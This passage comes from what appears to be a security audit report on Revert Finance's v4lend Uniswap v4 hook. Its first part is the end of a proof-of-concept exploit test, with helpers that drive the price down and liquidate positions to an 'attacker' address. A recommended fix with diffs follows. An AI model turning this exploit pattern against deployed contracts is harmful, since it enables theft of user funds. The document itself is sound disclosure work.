        (, int24 tick,,) = StateLibrary.getSlot0(poolManager, poolId);
        while (tick > MARKET_DROP_END_TICK) {
            _swapToken0ForToken1(MARKET_DROP_STEP_TOKEN0);
            (, tick,,) = StateLibrary.getSlot0(poolManager, poolId);
        }
        _setOracleValueFromPool();
    }

    // pool tick is below the lowest trigger tick (userB's -3 spacing)
    function _assertPriceBelowAllTriggerTicks() internal view {
        (, int24 tick,,) = StateLibrary.getSlot0(poolManager, poolId);
        assertLt(tick, -3 * poolKey.tickSpacing, "price crossed all three trigger ticks");
    }

    // the hook config of the position still has `mode` set
    function _assertModeStillSet(uint256 id, uint8 mode) internal view {
        (uint8 modeFlags,,,,,,,,,,,,) = hook.positionConfigs(id);
        assertEq(modeFlags, mode, "config still on");
    }

    // number of distinct trigger ticks in the hook's lower and upper trigger lists of this pool
    function _getTriggerTickCounts() internal view returns (uint32 lowerTickCount, uint32 upperTickCount) {
        (, lowerTickCount,) = hook.lowerTriggerAfterSwap(poolId);
        (, upperTickCount,) = hook.upperTriggerAfterSwap(poolId);
    }

    // true if the logs hold HookActionFailed(id, mode) emitted by the hook
    function _hookActionFailedEmitted(Vm.Log[] memory logs, uint256 id, RevertHookState.Mode mode)
        internal
        view
        returns (bool)
    {
        bytes32 topic = keccak256("HookActionFailed(uint256,uint8)");
        for (uint256 i; i < logs.length; ++i) {
            if (
                logs[i].emitter == address(hook) && logs[i].topics.length > 1 && logs[i].topics[0] == topic
                    && uint256(logs[i].topics[1]) == id && abi.decode(logs[i].data, (uint8)) == uint8(mode)
            ) {
                return true;
            }
        }
        return false;
    }

    // liquidation params for position `id`, collateral sent to the attacker, no minimum amounts
    function _liquidateParamsToAttacker(uint256 id) internal view returns (IVault.LiquidateParams memory) {
        return IVault.LiquidateParams({
            tokenId: id,
            amount0Min: 0,
            amount1Min: 0,
            recipient: attacker,
            deadline: block.timestamp,
            decreaseLiquidityHookData: ""
        });
    }

    // set the mock oracle position value to userA's position value at the pool price (A, B and C are identical)
    function _setOracleValueFromPool() internal returns (uint256 value) {
        value = _positionValueInToken1(userAId);
        v4Oracle.setMockPositionValue(value);
    }

    // value of a position's liquidity in currency1 at the pool price
    function _positionValueInToken1(uint256 id) internal view returns (uint256) {
        (, PositionInfo info) = positionManager.getPoolAndPositionInfo(id);
        (uint160 sqrtPriceX96,,,) = StateLibrary.getSlot0(poolManager, poolId);
        (uint256 amount0, uint256 amount1) = LiquidityAmounts.getAmountsForLiquidity(
            sqrtPriceX96,
            TickMath.getSqrtPriceAtTick(info.tickLower()),
            TickMath.getSqrtPriceAtTick(info.tickUpper()),
            positionManager.getPositionLiquidity(id)
        );
        return amount1 + _token0ToToken1(amount0, sqrtPriceX96);
    }

    // owner's wallet + remaining position value - remaining debt, in currency1 at the pool price
    function _netWorth(address owner, uint256 id) internal view returns (uint256) {
        (uint256 debt,,,,) = vault.loanInfo(id);
        return _walletValueInToken1(owner) + _positionValueInToken1(id) - debt;
    }

    // owner's token0 + token1 wallet balances, in currency1 at the pool price
    function _walletValueInToken1(address owner) internal view returns (uint256) {
        (uint160 sqrtPriceX96,,,) = StateLibrary.getSlot0(poolManager, poolId);
        return currency1.balanceOf(owner) + _token0ToToken1(currency0.balanceOf(owner), sqrtPriceX96);
    }

    // convert a token0 amount to token1 at the pool price: amount0 * sqrtPrice^2 / 2^192
    function _token0ToToken1(uint256 amount0, uint160 sqrtPriceX96) internal pure returns (uint256) {
        return FullMath.mulDiv(amount0, uint256(sqrtPriceX96) * sqrtPriceX96, 1 << 192);
    }
}

// stands in for the Universal Router: sells its whole balance of the input token on the given v4 pool and sends the output to the caller
contract MockUniversalRouter {
    IUniswapV4Router04 immutable router;

    constructor(IUniswapV4Router04 _router) {
        router = _router;
    }

    function execute(bytes calldata, bytes[] calldata inputs, uint256 deadline) external payable {
        (PoolKey memory key, bool zeroForOne) = abi.decode(inputs[0], (PoolKey, bool));
        IERC20 tokenIn = IERC20(Currency.unwrap(zeroForOne ? key.currency0 : key.currency1));
        uint256 amountIn = tokenIn.balanceOf(address(this));
        tokenIn.approve(address(router), amountIn);
        router.swapExactTokensForTokens({
            amountIn: amountIn,
            amountOutMin: 0,
            zeroForOne: zeroForOne,
            poolKey: key,
            hookData: "",
            receiver: msg.sender,
            deadline: deadline
        });
    }
}
```


## Recommendation
Do not walk the trigger lists at all while a vault the hook serves is in the middle of a transform. In `_afterSwap`, return early in that case, the same way it already returns for the hook's own swaps. The swap itself goes through, so a borrower's transform keeps working, but no trigger is popped and the cursor is not written back. The next swap made outside a transform walks from the unchanged cursor to the live price and runs every action whose trigger is still crossed, inside the usual oracle window. If the price has come back in the meantime, the triggers simply stay armed. Positions held outside the vault may run one swap later than before, but none of them is consumed. Any later swap made outside a transform, by any trader or a dust swap from a keeper or the position owner, resumes the walk, so the attacker can only postpone the actions while their own transforms hold the lock, never remove them.

[`RevertHookCallbacks.sol::_afterSwap` L101-L103](https://github.com/revert-finance/v4lend/blob/f6d0fb41b7487f60ce64e011312a956e184e2a75/src/hook/RevertHookCallbacks.sol#L101-L103):

```diff
        if (caller == address(this)) {
            return (this.afterSwap.selector, 0);
        }
+       // a swap sent from inside a vault transform cannot run vault actions: leave the triggers and the cursor for the next swap
+       if (_vaultTransformInProgress()) {
+           return (this.afterSwap.selector, 0);
+       }
```

The hook keeps its vaults only in the `_vaults` mapping, so it also needs a list to check. Declared next to `_vaults` in `RevertHookAccess`, which every delegatecall sidecar inherits, the shared storage layout stays aligned:

[`RevertHookAccess.sol::_setVault` L48-L51](https://github.com/revert-finance/v4lend/blob/f6d0fb41b7487f60ce64e011312a956e184e2a75/src/hook/RevertHookAccess.sol#L48-L51):

```diff
+   address[] internal _vaultList;

    function _setVault(address vault) internal {
        emit VaultSet(vault);
+       if (!_vaults[vault]) _vaultList.push(vault);
        _vaults[vault] = true;
    }

+   function _vaultTransformInProgress() internal view returns (bool) {
+       for (uint256 i; i < _vaultList.length; ++i) {
+           if (IVault(_vaultList[i]).transformedTokenId() != 0) return true;
+       }
+       return false;
+   }
```
